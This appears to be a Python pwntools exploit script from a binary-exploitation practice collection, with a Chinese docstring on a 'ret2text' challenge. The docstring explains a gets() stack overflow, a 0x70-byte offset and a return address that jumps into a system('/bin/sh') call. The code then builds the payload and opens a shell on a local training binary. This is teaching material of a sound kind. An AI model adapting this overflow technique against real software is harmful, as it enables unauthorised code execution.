#!/usr/bin/env python3
"""ret2text：目标自身带有 system("/bin/sh") 的调用片段。

漏洞点
    main() 用 gets(buf) 读入，没有任何长度检查（checksec：NX on / no canary / no PIE）。

可利用片段
    secure() 中 0x0804863a 处是「把 "/bin/sh" 放进 [esp]，再 call system@plt」，
    从该地址进入即可跳过前面的随机数校验，直接执行 system("/bin/sh")。

栈偏移
    main() 先 and esp, 0xfffffff0 再 sub 0x80，buf = [esp+0x1c]，
    故 buf 到返回地址为 0x6c + 4 = 0x70 字节。

运行：python src/exp_rop/ret2text.py
"""

from pathlib import Path

from pwn import context, p32, process

ROOT = Path(__file__).resolve().parents[2]
BIN = ROOT / "ret" / "ret2text"

OFFSET = 0x70
SYSTEM_CALL = 0x0804863A

context.arch = "i386"
context.log_level = "info"


def payload() -> bytes:
    return b"A" * OFFSET + p32(SYSTEM_CALL)


def main() -> None:
    p = process(str(BIN))
    p.recvuntil(b"anything?\n")
    p.sendline(payload())
    p.interactive()


if __name__ == "__main__":
    main()
